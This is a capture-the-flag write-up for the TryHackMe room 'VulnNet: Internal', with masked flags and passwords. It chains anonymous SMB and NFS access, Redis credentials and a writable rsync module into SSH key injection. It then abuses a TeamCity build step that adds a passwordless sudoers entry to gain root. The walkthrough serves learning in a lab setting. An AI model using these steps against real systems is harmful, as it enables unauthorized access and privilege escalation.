# TryHackMe - VulnNet: Internal

* **Platform:** TryHackMe
* **Room:** VulnNet: Internal
* **Difficulty:** Easy/Medium
* **Tools Used:** Nmap, smbclient, showmount, Redis CLI, rsync, SSH, TeamCity

## TL;DR Summary

```text
Port Enumeration
        ↓
SMB Share Enumeration
        ↓
NFS Configuration Leak
        ↓
Redis Authentication
        ↓
Internal Flag
        ↓
Rsync Credential Recovery
        ↓
SSH Key Injection
        ↓
TeamCity Port Forwarding
        ↓
TeamCity Command Execution
        ↓
Root Access
```

## Enumeration

I started with a full TCP scan to identify the exposed services.

```bash
export ip=10.10.10.10
nmap -Pn -sC -sV -p- $ip

PORT      STATE SERVICE
22/tcp    open  ssh
111/tcp   open  rpcbind
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
873/tcp   open  rsync
2049/tcp  open  nfs
6379/tcp  open  redis
8111/tcp  open  unknown
```

The scan revealed SMB, NFS, Redis, rsync, and a TeamCity service. I added the hostname supplied by the room to my hosts file.

```bash
echo "$ip internal.thm" | sudo tee -a /etc/hosts
10.10.10.10 internal.thm
```

## Analysis

### SMB Share

I checked for anonymous SMB shares.

```bash
smbclient -L //internal.thm/ -N

Sharename       Type
---------       ----
shares          Disk

smbclient //internal.thm/shares -N
smb: \> ls
  services.txt                         N    38
smb: \> get services.txt
getting file services.txt of size 38 as services.txt

cat services.txt
********************************
```

The exposed share contained the services flag.

### NFS Configuration

I enumerated the NFS exports.

```bash
showmount -e internal.thm

Export list for internal.thm:
/opt/conf *

sudo mkdir -p /mnt/vulnnet
sudo mount -t nfs internal.thm:/opt/conf /mnt/vulnnet -o nolock

find /mnt/vulnnet -maxdepth 2 -type f
/mnt/vulnnet/redis.conf
```

The Redis configuration contained an authentication password.

```bash
grep -i "requirepass" /mnt/vulnnet/redis.conf

requirepass ********************************
```

### Redis Enumeration

I used the recovered password to authenticate to Redis.

```bash
redis-cli -h internal.thm -a '********************************'

internal.thm:6379> keys *
1) "authlist"
2) "marketlist"
3) "internal flag"
4) "tmp"
5) "int"

internal.thm:6379> get "internal flag"
"********************************"
```

The internal flag was stored directly in Redis.

The `authlist` key was a list, so I read its contents with `lrange`.

```bash
internal.thm:6379> lrange authlist 1 9999999
1) "********************************"

echo '********************************' | base64 -d
Authorization for rsync://rsync-connect@127.0.0.1 with password ********************************
```

This exposed credentials for the rsync service.

### Rsync Enumeration

I enumerated the available rsync modules and the files module.

```bash
rsync rsync://rsync-connect@internal.thm/

files

rsync -av rsync://rsync-connect@internal.thm/files

receiving incremental file list
files/
files/sys-internal/
files/sys-internal/user.txt
files/sys-internal/.ssh/

sent 32 bytes  received 1,024 bytes

rsync -av rsync://rsync-connect@internal.thm/files/sys-internal/user.txt user.txt

receiving incremental file list
user.txt

cat user.txt
********************************
```

The rsync module exposed the home directory of the `sys-internal` user and contained the user flag.

## Exploitation

### SSH Key Injection Through Rsync

The `.ssh` directory was writable through the rsync module. I generated an SSH key pair and uploaded the public key as `authorized_keys`.

```bash
ssh-keygen -t rsa -b 2048 -f id_rsa -N ''

Generating public/private rsa key pair.
Your identification has been saved in id_rsa
Your public key has been saved in id_rsa.pub

rsync -av id_rsa.pub rsync://rsync-connect@internal.thm/files/sys-internal/.ssh/authorized_keys

Password: ********************************
sending incremental file list
id_rsa.pub

sent 512 bytes  received 96 bytes
```

I then connected to the target as `sys-internal`.

```bash
ssh sys-internal@internal.thm -i id_rsa

Welcome to Ubuntu Linux
sys-internal@vulnnet-internal:~$ whoami
sys-internal
```

### TeamCity Enumeration

The TeamCity installation was located in `/TeamCity`. Its readme stated that the service used port 8111 locally.

```bash
ls -la /TeamCity
ls -la /TeamCity/logs

ss -tulpn | grep 8111
tcp   LISTEN 0  100 127.0.0.1:8111  0.0.0.0:*
```

I searched the TeamCity logs for the super-user authentication token.

```bash
grep -i "token" /TeamCity/logs/catalina.out

[TeamCity] Super user authentication token: ********************************
(use empty username with the token as the password to access the server)
```

I forwarded the internal TeamCity port to my local machine.

```bash
ssh sys-internal@internal.thm -i id_rsa -L 8111:127.0.0.1:8111
```

I opened `http://127.0.0.1:8111` in a browser and logged in with:

* **Username:** empty
* **Password:** the masked TeamCity token recovered from `catalina.out`

## Privilege Escalation

After logging in as the TeamCity super user, I created a project and added a Command Line build step. The custom script granted passwordless sudo access to `sys-internal`.

```bash
echo "sys-internal ALL=(ALL) NOPASSWD:ALL" | sudo tee /etc/sudoers.d/sys-internal
Build finished successfully
```

I ran the build from the TeamCity interface, then returned to the SSH session and verified the privilege escalation.

```bash
sudo -l
User sys-internal may run the following commands on vulnnet-internal:
    (ALL) NOPASSWD: ALL

sudo su
whoami
root

cat /root/root.txt
********************************
```

## What We Learned

* Anonymous SMB shares can expose useful flags and internal information.
* NFS exports may reveal sensitive service configuration files.
* Redis keys and lists can contain credentials and flags.
* Writable rsync modules can be abused to inject SSH keys.
* Local-only services can be accessed through SSH port forwarding.
* TeamCity build steps execute commands on the host and can lead to root access when administrative access is exposed.
